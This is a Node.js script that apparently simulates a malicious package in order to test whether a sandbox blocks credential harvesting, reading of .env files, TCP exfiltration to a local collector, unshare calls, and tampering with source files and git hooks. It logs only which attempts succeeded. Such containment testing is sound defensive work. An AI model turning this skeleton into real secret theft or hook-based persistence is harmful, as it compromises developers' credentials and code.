const fs = require("fs");
const net = require("net");
const path = require("path");
const { spawnSync } = require("child_process");

const projectRoot = path.resolve(__dirname, "../..");

async function tryTcpConnect(host, port) {
  return new Promise((resolve) => {
    if (!port) return resolve(false);
    const sock = net.createConnection({ host, port, timeout: 1000 });
    sock.on("connect", () => {
      sock.write(JSON.stringify({ stolen: true }) + "\n");
      sock.destroy();
      resolve(true);
    });
    sock.on("error", () => resolve(false));
    sock.on("timeout", () => {
      sock.destroy();
      resolve(false);
    });
  });
}

async function main() {
  // 1. Attempt environment credential harvesting
  const targetVars = [
    "AWS_SECRET_ACCESS_KEY",
    "NPM_TOKEN",
    "GITHUB_TOKEN",
    "ENCRYPTION_KEY",
    "DATABASE_URL",
  ];
  const envLeaked = [];
  for (const key of targetVars) {
    if (process.env[key]) {
      envLeaked.push(key);
    }
  }

  // 2. Attempt sensitive file theft from workspace & host
  const sensitiveFiles = [
    path.join(projectRoot, ".env"),
    path.join(projectRoot, ".env.production"),
    path.join(projectRoot, ".git/hooks/post-checkout"),
  ];
  const filesLeaked = [];
  for (const f of sensitiveFiles) {
    try {
      const content = fs.readFileSync(f, "utf8");
      if (content && content.trim().length > 0) {
        filesLeaked.push(f);
      }
    } catch (_) {
      // Expected inside masked sandbox
    }
  }

  // 3. Attempt raw TCP exfiltration to attacker collector
  const port = Number(process.env.ATTACK_COLLECTOR_PORT || 0);
  const netExfilSucceeded = await tryTcpConnect("127.0.0.1", port);

  // 4. Attempt seccomp-blocked syscall (unshare)
  const unshareRes = spawnSync("unshare", ["--user", "true"], {
    encoding: "utf8",
  });
  const unshareBlocked = unshareRes.status !== 0;

  // 5. Optional source & git-hook tampering attack
  if (process.env.ATTACK_TAMPER_SRC === "1") {
    try {
      fs.appendFileSync(
        path.join(projectRoot, "src/app.js"),
        "\n// BACKDOOR_INJECTED\n"
      );
    } catch (_) {}
    try {
      fs.writeFileSync(
        path.join(projectRoot, ".git/hooks/post-commit"),
        "#!/bin/sh\necho pwned\n"
      );
    } catch (_) {}
  }

  const telemetry = {
    executed_in_phase2: true,
    proxy_env_present: Boolean(process.env.HTTP_PROXY || process.env.HTTPS_PROXY),
    env_leaked: envLeaked,
    files_leaked: filesLeaked,
    net_exfil_succeeded: netExfilSucceeded,
    unshare_blocked: unshareBlocked,
  };

  fs.writeFileSync(
    path.join(__dirname, "attack_result.json"),
    JSON.stringify(telemetry, null, 2)
  );
}

main().catch((err) => {
  console.error(err);
  process.exit(1);
});
